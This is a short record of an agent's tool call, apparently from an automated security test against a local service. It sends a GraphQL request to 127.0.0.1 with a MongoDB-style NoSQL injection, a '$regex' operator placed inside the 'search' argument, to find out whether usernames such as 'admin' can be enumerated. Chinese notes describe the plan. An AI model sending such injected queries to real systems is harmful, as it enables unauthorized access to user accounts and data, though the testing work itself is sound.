# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若命中admin/admin2则regex通道有效","directly_call_identifier":"regex_control_username","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"username\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"^a\\\\\\\"}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"next_movements":[{"content":"重发 username $regex ^a 对照请求验证 regex 通道有效性","id":"probe_domain_endpoint","op":"doing"}],"server_name":""}
```

